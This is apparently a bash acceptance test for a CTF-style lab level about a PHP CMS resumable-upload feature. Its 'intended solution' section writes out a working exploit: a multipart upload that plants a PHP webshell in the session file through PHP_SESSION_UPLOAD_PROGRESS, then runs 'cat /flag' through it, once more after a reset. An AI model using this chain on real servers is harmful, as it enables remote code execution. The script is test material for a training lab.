#!/usr/bin/env bash
# 第 38 关验收：正常业务 / 预期解（upload_progress 先于业务代码）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8138

echo "== 第 38 关 · Folio CMS 断点续传 =="
lab_down; lab_up; lab_wait /healthz.php

printf '\n[1] 正常业务\n'
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -d "name=campaign-video.mp4" -d "size=10485760" "$BASE/task.php" || true)
assert_contains "$redir" "created=7001" "续传任务登记成功并回到列表"
page=$(curl -sS "$BASE/index.php")
assert_contains "$page" "campaign-video.mp4" "任务列表出现登记的文件"
assert_contains "$page" "已暂停" "维护期间任务显示为暂停"
prog=$(curl -sS "$BASE/progress.php?id=7001")
assert_contains "$prog" '"ok":true' "进度接口可按任务编号查询"
assert_contains "$prog" '"campaign-video.mp4"' "进度接口返回业务文件名"

printf '\n[2] 反例：业务通道拒绝数据块\n'
printf 'chunk-data' > "$TMP/chunk.bin"
code=$(curl -sS -o "$TMP/chunk-body" -w '%{http_code}' \
  -F "id=7001" -F "chunk=@$TMP/chunk.bin;filename=part-01.bin" \
  "$BASE/chunk.php" || true)
assert_eq "$code" "403" "维护期间数据块被业务代码拒绝"
assert_contains "$(cat "$TMP/chunk-body")" "正在维护" "拒绝文案是业务提示"
assert_not_contains "$(cat "$TMP/chunk-body")" "flag{" "拒绝响应不包含目标内容"

printf '\n[3] 预期解：上传进度在业务代码之前写入会话\n'
SID='lab38attack'
python3 - "$TMP/req.bin" <<'PY'
import sys
b = '----lab38'
name = '<?php echo shell_exec($_GET[0]);?>.png'
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\njob38\r\n'
    f'--{b}\r\nContent-Disposition: form-data; name="chunk"; filename="{name}"\r\n'
    f'Content-Type: application/octet-stream\r\n\r\nchunk-data\r\n'
    f'--{b}--\r\n'
).encode()
open(sys.argv[1], 'wb').write(body)
PY
code=$(curl -sS -o "$TMP/upload-body" -w '%{http_code}' \
  -H "Content-Type: multipart/form-data; boundary=----lab38" \
  -H "Cookie: foliosid=$SID" \
  --data-binary "@$TMP/req.bin" "$BASE/chunk.php" || true)
assert_eq "$code" "403" "带进度字段的数据块仍被业务代码拒绝"
assert_contains "$(cat "$TMP/upload-body")" "正在维护" "业务层没有接受该文件"
sess=""
for _ in $(seq 1 40); do
  sess=$(curl -sS "$BASE/sessions/sess_$SID?0=cat%20/flag" 2>/dev/null || true)
  case "$sess" in *"$FLAG"*) break ;; esac
  sleep 0.1
done
assert_contains "$sess" "$FLAG" "进度快照被当作页面执行并读到 flag"
assert_contains "$(curl -sS "$BASE/index.php")" "campaign-video.mp4" "业务页面没有被破坏"

printf '\n[4] 无剧透\n'
lab_spoiler / /index.php /progress.php?id=7001 /_folio/assets/admin.js

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz.php
SID='lab38again'
python3 - "$TMP/req2.bin" <<'PY'
import sys
b = '----lab38'
name = '<?php echo shell_exec($_GET[0]);?>.png'
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\njob38\r\n'
    f'--{b}\r\nContent-Disposition: form-data; name="chunk"; filename="{name}"\r\n'
    f'Content-Type: application/octet-stream\r\n\r\nchunk-data\r\n'
    f'--{b}--\r\n'
).encode()
open(sys.argv[1], 'wb').write(body)
PY
curl -sS -o /dev/null -H "Content-Type: multipart/form-data; boundary=----lab38" \
  -H "Cookie: foliosid=$SID" --data-binary "@$TMP/req2.bin" "$BASE/chunk.php" || true
out=$(curl -sS "$BASE/sessions/sess_$SID?0=cat%20/flag" || true)
assert_contains "$out" "$FLAG" "重置后同一链路仍然成立"
assert_contains "$(curl -sS "$BASE/index.php")" "还没有续传任务" "重置后任务列表已清空"

lab_finish
